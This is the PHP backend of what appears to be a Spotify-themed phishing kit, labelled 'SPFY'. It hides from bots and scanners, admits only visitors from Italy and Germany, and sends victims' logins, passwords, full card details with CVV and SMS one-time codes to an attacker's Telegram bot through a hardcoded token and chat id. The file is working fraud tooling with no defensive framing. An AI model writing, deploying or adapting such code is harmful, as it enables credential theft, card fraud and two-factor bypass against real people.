<?php

// ============================================================
//  Telegram information
// ============================================================
$token = "6328364577:AAHmSpYKEfreHIZ8NiDYHLZgy3lb9L7mcXU";
$id    = "5995238784";

// ============================================================
//  Anti-bot + Geo-restriction (only IT / DE allowed)
// ============================================================

// 1) Block obvious bots by user-agent
$ua = $_SERVER['HTTP_USER_AGENT'] ?? '';
$botPatterns = '/bot|crawl|spider|slurp|curl|wget|python|php|java|node|axios|okhttp|go-http|libwww|scrapy|httpclient|postman|insomnia|facebookexternalhit|whatsapp|telegrambot|discordbot|bingpreview|googlebot|yandex|baidu|duckduckbot/i';
if ($ua === '' || preg_match($botPatterns, $ua)) {
    header("HTTP/1.0 404 Not Found");
    exit;
}

// 2) Require POST for the logging endpoints
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    header("HTTP/1.0 404 Not Found");
    exit;
}

// 3) Geo-restriction: allow only Italy (IT) and Germany (DE)
function geo_allowed(): bool {
    $ip = $_SERVER['REMOTE_ADDR'] ?? '';

    // Localhost / private ranges are never real visitors -> block
    if ($ip === '' || filter_var($ip, FILTER_VALIDATE_IP) === false) return false;
    if (preg_match('/^(127\.|10\.|192\.168\.|172\.(1[6-9]|2\d|3[0-1])\.|::1$|fc|fd)/', $ip)) return false;

    // Cache geolocation per IP for 24h
    $cacheFile = sys_get_temp_dir() . '/geo_' . md5($ip) . '.json';
    if (is_file($cacheFile) && (time() - filemtime($cacheFile)) < 86400) {
        $cached = json_decode(file_get_contents($cacheFile), true);
        if (isset($cached['countryCode'])) {
            return in_array(strtoupper($cached['countryCode']), ['IT', 'DE'], true);
        }
    }

    // Query free geolocation API (ip-api.com, 45 req/min free tier)
    $ctx = stream_context_create(['http' => ['timeout' => 3]]);
    $resp = @file_get_contents("http://ip-api.com/json/{$ip}?fields=status,countryCode", false, $ctx);
    if ($resp !== false) {
        $data = json_decode($resp, true);
        if (($data['status'] ?? '') === 'success' && isset($data['countryCode'])) {
            @file_put_contents($cacheFile, json_encode($data));
            return in_array(strtoupper($data['countryCode']), ['IT', 'DE'], true);
        }
    }

    // Fallback: Accept-Language check (weak, but better than nothing)
    $lang = strtolower($_SERVER['HTTP_ACCEPT_LANGUAGE'] ?? '');
    if (strpos($lang, 'it') !== false || strpos($lang, 'de') !== false) return true;

    return false;
}

if (!geo_allowed()) {
    header("HTTP/1.0 404 Not Found");
    exit;
}

// 4) Simple per-IP rate limit: max 20 requests per 10 minutes
function rate_limited(): bool {
    $ip = $_SERVER['REMOTE_ADDR'] ?? '';
    $file = sys_get_temp_dir() . '/rl_' . md5($ip) . '.txt';
    $now = time();
    $window = 600; // 10 minutes
    $max = 20;

    $hits = [];
    if (is_file($file)) {
        $raw = @file_get_contents($file);
        if ($raw) $hits = array_filter(array_map('intval', explode(',', $raw)), fn($t) => $t > $now - $window);
    }
    if (count($hits) >= $max) return true;

    $hits[] = $now;
    @file_put_contents($file, implode(',', $hits));
    return false;
}

if (rate_limited()) {
    header("HTTP/1.0 429 Too Many Requests");
    exit;
}

// ============================================================
//  Telegram sender
// ============================================================
function call($msg, $rms = null){
    global $token;
    global $id;
    $info = "


    
/- MORE INFO -/
IP: ".$_SERVER['REMOTE_ADDR']."
TIME: ".date("m/d/Y h:i:sa");

    $c = curl_init('https://api.telegram.org/bot'.$token.'/sendMessage?chat_id='.$id.'&text='.urlencode($msg.$info));
    curl_setopt($c, CURLOPT_SSL_VERIFYPEER, false);
    curl_setopt($c, CURLOPT_RETURNTRANSFER, true);
    $res = curl_exec($c);
    curl_close($c);
    return $res;
}

// ============================================================
//  Endpoints
// ============================================================
if(isset($_POST['user'])){
    call("/- SPFY LOG -/
User : ".$_POST['user']."
Pass : ".$_POST['pass']);
    return;
}

if(isset($_POST['name'])){
    call("/- SPFY CARD -/
Name : ".$_POST['name']."
Cc : ".$_POST['cc']."
Exp : ".$_POST['exp']."
Cvv : ".$_POST['cvv'] );
    return;
}

if(isset($_POST['sms'])){
    call("/- SPFY SMS -/
CODE : ".$_POST['sms']);
    return;
}

header("HTTP/1.0 404 Not Found");

?>